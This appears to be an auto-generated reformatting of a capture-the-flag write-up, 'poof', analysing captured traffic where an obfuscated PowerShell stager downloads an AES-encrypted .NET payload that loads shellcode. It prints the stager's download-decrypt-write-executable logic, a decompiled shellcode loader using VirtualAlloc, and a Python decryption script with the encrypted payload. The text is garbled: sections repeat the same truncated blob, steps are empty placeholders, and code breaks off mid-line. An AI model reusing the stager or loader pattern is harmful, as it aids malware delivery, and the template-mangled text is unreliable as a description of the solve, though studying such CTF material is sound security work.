# poof

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AA2D1914EB0BE0E3`
> Repository: UofTCTF/uoftctf-2025-chals-public
> Original path: poof/solve/writeup.md
> Source: https://github.com/UofTCTF/uoftctf-2025-chals-public/blob/86cbd20dd46d8548862b448eb1730a1ee998cdb3/poof/solve/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** Uoftctf 2025 Chals Public
**Difficulty:** 

## Description

In TCP stream 37, we see an obfuscated Powershell script: After some deobfuscation, we get a good idea of what the script is doing: TCP stream 42 has the encrypted binary: Decrypting the payload, we retrieve a .Net executable Decompiling it with DNSpy, we find an interesting function that seems to be decrypting shellcode: using System; using System.Diagnostics; using System.Runtime.CompilerServices; using System.Runtime.InteropServices; namespace Kljansdfkansdf { // Token: <REDACTED_SECRET> RID: 3 [NullableContext(1)] [Nullable(0)] public class Kljansdfkansdf { // Token: <REDACTED_SECRET> RID: 9 RVA: 0x00002080 File Offset: 0x00000280 public static void kjfadsiewqinfqniowf(byte[] ncuasdhif) { uint num = Win32.VirtualAlloc(0U, (uint)ncuasdhif.Length, Win32.MEM_COMMIT, Win32.PAGE_READWRITE); Marshal.Copy(ncuasdhif, 0, (IntPtr)((UIntPtr)num), ncuasdhif.Length); uint num2; Win32.VirtualProte

## Concept

In TCP stream 37, we see an obfuscated Powershell script: After some deobfuscation, we get a good idea of what the script is doing: TCP stream 42 has the encrypted binary: Decrypting the payload, we retrieve a .Net executable Decompiling it with DNSpy, we find an interesting function that seems to be decrypting shellcode: using System; using System.Diagnostics; using System.Runtime.CompilerServices; using System.Runtime.InteropServices; namespace Kljansdfkansdf { // Token: <REDACTED_SECRET> RID: 3 [NullableContext(1)] [Nullable(0)] public class Kljansdfkansdf { // Token: <REDACTED_SECRET> RID: 9 RVA: 0x00002080 File Offset: 0x00000280 public static void kjfadsiewqinfqniowf(byte[] ncuasdhif) { uint num = Win32.VirtualAlloc(0U, (uint)ncuasdhif.Length, Win32.MEM_COMMIT, Win32.PAGE_READWRITE); Marshal.Copy(ncuasdhif, 0, (IntPtr)((UIntPtr)num), ncuasdhif.Length); uint num2; Win32.VirtualProte

## Objective

Reproduce the documented solution for poof and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, file, pycryptodome

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** GET /kcaswqcd.ps1 HTTP/1.1
Host: {target_ip}
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:134.0) Gecko/20100101 Firefox/134.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: keep-alive
Referer: http://{target_ip}/
Upgrade-Insecure-Requests: 1
Priority: u=0, i

HTTP/1.0 200 OK
Server: SimpleHTTP/0.6 Python/3.11.2
Date: Thu, 09 Jan 2025 03:57:09 GMT
Content-type: application/octet-stream
Content-Length: 4485
Last-Modified: Thu, 09 Jan 2025 03:55:35 GMT

 sEt-ITeM  ('VARIABlE:'+'V'+'s'+'52a'+'r')  ( [TyPe]("{0}{1}{2}" -f't','ExT','.EncOdinG'))  ;  SeT-vArIaBle  ("{1}{0}" -f'f','y8') (  [tyPE]("{2}{4}{3}{6}{5}{0}{1}"-f '.ENC','ODInG','s','TeM.T','yS','T','Ex')  )  ; sEt-iteM  ("vAriaB"+"l"+"E:G7P2"+"S"+"H")  ( [tYpE]("{1}{3}{2}{0}{4}"-f'.a','S','OgRaphy','EcURiTy.CRypt','eS')  ) ;  SET-ITEM  ("{0}{4}{1}{2}{3}" -f 'vAR','BLE:9','n','GZ','ia')  (  [TYPe]("{3}{1}{7}{8}{4}{5}{6}{0}{2}" -f'pHeR','ECUritY.c','MOde','S','Y.','c','I','RYPTogRap','H')  ) ;SET-Item ('variabl'+'e:Z'+'kvA'+'2O') ( [TyPE]("{0}{3}{1}{5}{7}{6}{2}{4}{8}" -F'seCUrIt','O','DDI','Y.cRYPT','nG','G','Pa','RaPhy.',

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** # Define the encoding type
$encodingType = [System.Text.Encoding]::UTF8

# Define AES encryption parameters
$aes = [System.Security.Cryptography.Aes]::Create()
$aes.Key = $encodingType.GetBytes("sksd89D2G0X9jk2fF1b4S2a7Gh8aVk0L")
$aes.IV = $encodingType.GetBytes("Md33eFa0ZwNx2qY1LjK6X9t3G7oN45m5")
$aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
$aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7

# Generate a unique filename for the executable
$exeFileName = ([System.GUID]::New().ToString()) + ".exe"
$exeFilePath = "$env:temp\$exeFileName"

# Define the URL to download the encrypted payload
$url = "http://{target_ip}/82nvdkandf.bin"

# Download the encrypted payload
$response = Invoke-WebRequest -Method Get -Uri $url

# Create a memory stream from the downloaded content
$fileStream = New-Object System.IO.MemoryStream -ArgumentList ($response.Content)

# Create a decryptor using the AES settings
$decryptor = $aes.CreateDecryptor()

# Create a CryptoStream to handle decryption
$cryptoStream = New-Object System.Security.Cryptography.CryptoStream -ArgumentList ($fileStream, $decryptor, [System.Security.Cryptography.CryptoStreamMode]::Read)

# Create a memory st

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** GET /82nvdkandf.bin HTTP/1.1
Host: {target_ip}
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:134.0) Gecko/20100101 Firefox/134.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: keep-alive
Referer: http://{target_ip}/
Upgrade-Insecure-Requests: 1
Priority: u=0, i

HTTP/1.0 200 OK
Server: SimpleHTTP/0.6 Python/3.11.2
Date: Thu, 09 Jan 2025 03:57:15 GMT
Content-type: application/octet-stream
Content-Length: 13344
Last-Modified: Thu, 09 Jan 2025 03:55:42 GMT

efaa6b6024bae0f90481d9fb4ab40a3fdae65178707b33faed3c3da1d51314fb234946c6bd9ebd370ad51dee595bda78411e205eef053c65e77b675935148f582ca7a3535891615d684ef5924ded74e2493e8910d0e52afbf1580ad085125af1c31691da97275496899951d6f500144cdcdbf8720bd0dadf53323f02307c03ecfe17118551fce4a8a33b4b1a589c08bf63406e05684d286091cd539d4c2844d1eacd6a3fbafb602505fa3dc40af5e265cb256d4377234c3402a52994bfa8c88651d557d3f13d40a67f8e43ecfe9571f8e1dbd51face8e998cf313ce05396976691705ce733face2823795ee7c56791d0519f3b33e439d7023ad5c80fd6322d0fe8bef3e99668714227e25b6b692f2e19c348c48b129efda5816a9aef3ad2acf3216cf43581f917e4e9b940b9dba07245f0f849ebbb6c86f723becf

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```py
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

def decrypt_payload(encrypted_hex: str, key: bytes, iv: bytes) -> bytes:
    encrypted_bytes = bytes.fromhex(encrypted_hex)
    cipher = AES.new(key, AES.MODE_CBC, iv)
    decrypted = unpad(cipher.decrypt(encrypted_bytes), AES.block_size)
    return decrypted

def main():
    key = "sksd89D2G0X9jk2fF1b4S2a7Gh8aVk0L".encode()
    iv = "Md33eFa0ZwNx2qY1LjK6X9t3G7oN45m5"[0:16].encode()
    payload = "efaa6b6024bae0f90481d9fb4ab40a3fdae65178707b33faed3c3da1d51314fb234946c6bd9ebd370ad51dee595bda78411e205eef053c65e77b675935148f582ca7a3535891615d684ef5924ded74e2493e8910d0e52afbf1580ad085125af1c31691da97275496899951d6f500144cdcdbf8720bd0dadf53323f02307c03ecfe17118551fce4a8a33b4b1a589c08bf63406e05684d286091cd539d4c2844d1eacd6a3fbafb602505fa3dc40af5e265cb256d4377234c3402a52994bfa8c88651d557d3f13d40a67f8e43ecfe9571f8e1dbd51face8e998cf313ce05396976691705ce733face2823795ee7c56791d0519f3b33e439d7023ad5c80fd6322d0fe8bef3e99668714227e25b6b692f2e19c348c48b129efda5816a9aef3ad2acf3216cf43581f917e4e9b940b9dba07245f0f849ebbb6c86f723becf428a6d0151032f46db4124634912f710c5ccd324da52d3842a9a28dbbfb6e27535d1af3a3ef55bf7178b6dcea62469eac379c35b9bd92b3f6e0767fa7148827ab773f5df15d5680e85dc6c5c958de9fe73ed42843725cbcf34492703021bc4271e7e6c3047a4cc4050dd1660591bb7afd38bd5b6460b5c8b19bc641b55a5c24b943ff9aee5e236f36aabdc55f52008a764b4086dd4cc81b89bb613d2cce2a2bdd406d10c7fd9a50630720a2a52877f574cac055d72ebad8c9b5863f356a1d002399969ab6b71e124117209f82f3ad346057fcf91f0dd5ba1380b21335d70dd3cd35e977319ea37de2beee7f5adf96625b07a00437ebfdcc0087c30796c7bf900fd2d5ab1d26b58162662733677bc4ec61ee23caf0575232f03589ef0a7a7f4165e8e656e706683e4e70a937bf70bd4d30def8c8da21f1bc423e2971786c1787b8c9ddada40652ede22e0c0ae01ba0aa7e8e34faf859879e41b530151aaa30f9a8b4ff0bb485563aeabd4ddeb078b1a0e689f35be58e4ef846d9b6aa9b323e4dd5c6f56b836cefd3b8e49bd023590be7428c6ca0b8f3ecf52b80e5d1d500e283d61164100288b7fd78a5e8392962dd5aefe3112d3fd68a5a0dc4188137570f8bcabcd254e8aac1835563619b6310d54efbb1ffa1edc634fd7841aeb1e0dfb37cfc631492b569c909a0a35c9f857205a9be1ada6b636bb127c151c01f4ba2b0df741188c75ebe50e55efd430c14d7bcf1748a164d50de762bbc3ea00875fcdc62506664f269beb71cbbabe4df31d91327ee83b57151f03fa4c989b36d6495fb06a4e7c9c9404486a7c824d5d242e102a3792eb5988fe0007280790667b0a0421b39dced20c935e192445b4a7194bb9fdba77a54c9bf517c30c4cdd0ff755f5a932da622ba8cd666833b5a7dadcb2bc0c8a2d925331dc2df0c53bb561b72009d448b1015e3aee5933cc0600d8ffa30608aa369a25a9c0ac40fa819136b41ea15d5fef07dcba5c6b5aae603993a107fb002d63bf55ea1a517a7a0e24d1cb865e2769d4293cacee6a62939834e2dd6427753af27f79938b0df6614eae69c0d45da43439e0eb51efa4445da3656aa0b15a315193d0a3f1932f5832516e52f273af2c236eea30ac9c24f4904fdae7b670b486ca761816ce2b6c560a4b29c229db9d4b4b4975e59d14d537fd9fe9a5518c53238045bd95f5bde6e7ca888924aaa4fc777573a14d975a5da291310dde2ca37886f266ff3d083ad2866b7881c856371f4f3ff98b2c3b545fd18959892c358e321eccdb4372e367eb325b0cf65f727c970ed32a7457b9079be1ca63132833b6d0e8caee319ddc31943a6860f878ef849827542c235f171e489248f29d0891ba89d06cb2e5f85ef18a324973d1717f6ff1b00aa4daeda44b33aeeee3196854ddd470abfad77dbc500ec25cdce4425bfbb19b4104d70442066e44b677cbcec9c5f1c051f22c01b8b9d1187a578089ef5ebadf7ed1740303d821155874a896012a33df21d25fb0682aa8ee862493d989f18768da0640eed363216c82bee3d41de1d9d91879da5a75d74292f95c11837dad719fbd1b7ed2dffc3e5c574c03b0282445de26a088a3acf68638f010a9b485bab04aa1e562fbf7c388450e179fe06101d02c7c995307ca138ea8e570d617ae5460b447d5662fffb205789344335042c93f2d686959e77338866694dbaf6023727504501d3fec982e7003286ccb3f5eed65744c9c67f070a36a5aba3a9b90290a01ba78768417bf6b7a290e3cd5712d22a30d257b28945b02840d7ae560ef4a2038b6610de4df84343f6bbb678ab1626727ef44c181c453e78e7885537adec8cb741a13501ac21cdf81880d864c1f662dc9b55533bbb431a5bb9a051af07b5af346c25302682c7a896172e34c69f6b9b0459fff8f4d52e7cef9aa0f3779a55a893de1855788c4ead2e504d551425809bb341082ca617dffe32220a293cbacf1d84a838b114714bb7e797504848261cf06205cd38db67e6adc79a63d340d319ef8adfe95bd724ed831f8b222cdbbf6d3412284190868961b4112e625d677de3f1b7b7d2edda6fbc7adb3a194472d62a0211ed19074744ce6059b85c8c20ff754ecaa18f129e6edd9ad1ba9613b2ed75dc6a01f25fed7b2f0469c00f32b9c41f2d1ec396789fc4d24af823b07c13c3e86b786241668cd6150978027750069a428b46b2121b299bd83ab0562cf433c9030af9fbe6796c5709dc86a02cf2960e359f4d5e199eb4f498b583b86394702e39d45773dd12e133d606c16b29875446d7dda325f79289d3850c63dbab2d0ec6a823383bfa85d6d12559556fc5a9be1f89ca2505f12221cad106eb85a32d19d822ee8553c223b8fc197a2911de8a7bbdc78f8ba5bc9db013923db69828a82a88d94d9f2e4963f718f7771e0e537a6f4736a4c1b849256861d77a398cfd3dfb8c4b1618bbb7c2d0638317828098d8bc202e93cea341312bc7170ff25de66cdddc4605ecdb9eb80fcf37c2668d59a9285f01045330de730fad3105197fdc35e4e1701a84d6a91464f28d05f4f7783e64eb2614ed80b303120780cb38dc86b16ec7db91ecf60cd32347410f90f25e2c7f3ce54777bbfb35f630c0783eaa1b9b6b8e63cd36fafee0eda271511cd1fd6606ae473117d21d91b0b45903c27dd80170068e2f546675ff6ad3cac7bd4e6d8ca17cbe1d7c3a005d433e3662f25f7ed11f9f5d8bfade083d3a09a760a9cb54b6720b9464d78
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
└─$ file decrypted.bin
decrypted.bin: PE32 executable (console) Intel 80386 Mono/.Net assembly, for MS Windows, 3 sections
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** Writing a script to decrypt the shellcode:

## Source

- Repository: `UofTCTF/uoftctf-2025-chals-public`
- Path: `poof/solve/writeup.md`
- Commit: `86cbd20dd46d8548862b448eb1730a1ee998cdb3`
- URL: https://github.com/UofTCTF/uoftctf-2025-chals-public/blob/86cbd20dd46d8548862b448eb1730a1ee998cdb3/poof/solve/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
